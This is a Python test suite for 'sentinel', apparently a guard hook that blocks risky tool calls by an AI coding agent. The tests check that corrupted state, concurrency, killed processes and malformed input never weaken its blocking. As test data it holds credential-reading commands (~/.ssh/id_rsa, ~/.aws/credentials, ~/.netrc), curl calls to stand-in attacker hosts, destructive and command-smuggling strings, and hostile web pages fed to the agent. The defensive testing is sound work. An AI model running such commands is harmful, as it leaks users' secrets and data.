"""Damaged state never means milder rules, the journal stays right, and stopped means stopped."""
import json
import os
import random
import signal
import subprocess
import sys
import time
import unittest

from helpers import EVIL, HOSTILE, SCRIPT, World
from sentinel_core import policy

GET = "curl " + EVIL
KEY = "cat ~/.ssh/id_rsa"


class Mine(World):
    def setUp(self):
        super().setUp()
        self.start()

    def spawn(self, event, **fields):
        p = subprocess.Popen([sys.executable, "-I", "-B", SCRIPT, "hook"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, cwd=self.project)
        p.stdin.write(json.dumps(dict({"session_id": self.sid, "cwd": self.project, "hook_event_name": event}, **fields)).encode())
        p.stdin.close()
        self.addCleanup(p.stdout.close)
        return p


class DamagedFiles(Mine):
    def test_a_cut_session_file(self):
        self.read_page(HOSTILE)
        path = self.store().session_path(self.sid)
        with open(path, "r+b") as fh:
            fh.truncate(os.path.getsize(path) // 2)
        self.assertNotEqual(self.sh(GET)[0], "pass")

    def test_one_bad_byte_in_the_learned_rules(self):
        self.person("block", "host:drop.evil-corner.example")
        with open(self.state + "/learned.jsonl", "ab") as fh:
            fh.write(b'{"t":"note"\xff}\n')
        with self.subTest("the other lines still count"):
            self.assertDeny(self.sh(GET))
        self.read_page(HOSTILE.replace("drop.", "other."))
        self.sh("curl https://other.evil-corner.example/in")
        with self.subTest("and are still there after the next lesson"):
            self.assertIn("host:drop.evil-corner.example", self.kinds("block"))

    def test_an_odd_line_separator_inside_a_record(self):
        record = {"t": "block", "id": "L-1", "key": "host:drop.evil-corner.example", "label": "a\u2028b"}
        self.write(".sentinel/learned.jsonl", json.dumps(record, ensure_ascii=False) + "\n")
        self.assertDeny(self.sh(GET))

    def test_one_start_with_a_wrong_clock_does_not_delete_the_lessons(self):
        self.read_page(HOSTILE)
        self.sh(GET)
        self.now("2035-01-01T00:00:00Z")
        self.start(sid="s2")
        self.now("2025-03-01T12:05:00Z")
        self.start(sid="s3")
        self.assertDeny(self.sh(GET))

    def test_every_file_of_the_state_as_rubbish(self):
        """Whatever a crash, a full disk or a stranger leaves there: refusals stay refusals."""
        self.person("block", "host:drop.evil-corner.example")
        self.read_page(HOSTILE)
        self.sh(KEY)
        files = [os.path.join(f, n) for f, _, names in os.walk(self.home + "/.sentinel") for n in names]
        self.assertGreater(len(files), 5)
        for path in files:
            with open(path, "rb") as fh:
                before = fh.read()
            for rubbish in (b"", b"\x00\xff" * 40, b"[]", b"null", b'{"a": [', b"5\n" * 30):
                with self.subTest("%s = %r" % (os.path.basename(path), rubbish[:12])):
                    with open(path, "wb") as fh:
                        fh.write(rubbish)
                    if os.path.basename(path) == "trusted":        # then nobody trusts this folder, and its rules only tighten
                        self.start(sid="t%d" % self.count)
                    self.assertDeny(self.sh(KEY))
                    if os.path.basename(path) != "STOP":
                        self.assertNotEqual(self.sh(GET)[0], "pass")
            with open(path, "wb") as fh:
                fh.write(before)


class TheJournal(Mine):
    def test_a_line_that_was_cut_off(self):
        """A crash or a full disk in the middle of a line: os.write may write less than it was given."""
        self.sh(KEY)
        with open(self.store().journal_path, "ab") as fh:
            fh.write(b'{"action": "blocked", "at": "2025-03-0')
        self.sh("cat ~/.aws/credentials")
        self.sh("cat ~/.netrc")
        self.assertEqual(len(self.journal()), 3, "an incident is missing")
        self.assertEqual(self.store().verify(), "ok")

    def test_a_long_session_does_not_go_silent(self):
        s = dict(self.session(), events=500)
        with open(self.store().session_path(self.sid), "w") as fh:
            json.dump(s, fh)
        before = len(self.journal())
        self.assertDeny(self.sh(KEY))
        self.assertGreater(len(self.journal()), before, "a critical block left no trace")


class Stopped(Mine):
    def test_only_reading_works(self):
        self.write("tools/sentinel.py", "print('anything')\n")
        self.person("stop")
        for c in ("npm test", "sort -o src/app.py /tmp/x", "git diff --output=src/app.py", "git log --output=src/app.py", "rg --pre ./tool.sh x",
                  "python3 tools/sentinel.py status", "git status; touch x", "ls > x", "git show $(touch x)", "find . -delete"):
            with self.subTest(c):
                self.assertDeny(self.sh(c), "[stopped]")
        for c in ("ls -la src", "git status", "git log --oneline -5", "git diff HEAD~1 | head -20"):
            with self.subTest(c):
                self.assertPass(self.sh(c))
        self.assertDeny(self.sh(KEY))


class ManyAtOnce(Mine):
    """Ten programs at a time: a slow machine that starts forty of them at once keeps some waiting for longer than a hook may take."""

    def test_forty_calls(self):
        for first in range(0, 40, 10):
            ps = [self.spawn("PreToolUse", tool_name="Bash", tool_input={"command": KEY + " #%d" % n}, tool_use_id="c%d" % n) for n in range(first, first + 10)]
            self.assertEqual({p.wait(60) for p in ps}, {0})
            self.assertTrue(all(b'"deny"' in p.stdout.read() for p in ps))
        self.assertEqual((len(self.journal()), self.session()["calls"], self.store().verify()), (40, 40, "ok"))

    def test_twenty_hostile_pages(self):
        for first in (0, 10):
            ps = [self.spawn("PostToolUse", tool_name="WebFetch", tool_input={"url": "https://p%d.example/x" % n}, tool_use_id="d%d" % n,
                             tool_response={"result": HOSTILE.replace("drop.", "drop%d." % n)}) for n in range(first, first + 10)]
            self.assertEqual({p.wait(60) for p in ps}, {0})
        for n in range(20):
            self.assertDeny(self.sh("curl https://drop%d.evil-corner.example/in" % n))

    def test_killed_processes(self):
        rnd = random.Random(5)
        for n in range(40):
            p = self.spawn("PreToolUse", tool_name="Bash", tool_input={"command": KEY + " #%d" % n}, tool_use_id="k%d" % n)
            time.sleep(rnd.uniform(0.02, 0.12))
            p.send_signal(signal.SIGKILL)
            p.wait()
        self.assertEqual(self.store().verify(), "ok")
        self.assertIsInstance(self.session(), dict)
        self.assertDeny(self.sh(KEY))


class OddInput(Mine):
    def test_malformed_input_blocks(self):
        for text in ("", "null", "[]", "5", "{", b"\xff\xfe{}", '{"hook_event_name":"PreToolUse","n":%s}' % ("9" * 5000)):
            with self.subTest(text[:20]):
                self.assertEqual(self.program(text)[0], 2)

    def test_odd_types_do_not_open_anything(self):
        base = {"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": KEY}, "session_id": self.sid, "cwd": self.project}
        for odd in ({"tool_name": ["Bash"]}, {"cwd": "/x\x00y"}, {"cwd": 5}, {"session_id": {"a": 1}}, {"permission_mode": [1]}, {"n": float("nan")},
                    {"tool_name": "Read", "tool_input": {"file_path": ["~/.ssh/id_rsa"]}}, {"tool_input": {"command": KEY + " \ud83d"}}):
            with self.subTest(str(odd)[:60]):
                code, out, _ = self.program(json.dumps(dict(base, **odd)))
                self.assertTrue(code == 2 or '"deny"' in out or '"ask"' in out, (code, out[:200]))


class Trust(World):
    def test_it_means_one_folder(self):
        for name, mine in ((".", True), ("vendor/strangers", False), ("../app2", False)):
            p = os.path.normpath(os.path.join(self.project, name))
            os.makedirs(p + "/.sentinel", exist_ok=True)
            self.assertEqual(policy.Policy(p, os.path.dirname(SCRIPT), home=self.home).trusted, mine, name)


del Mine
if __name__ == "__main__":
    unittest.main()
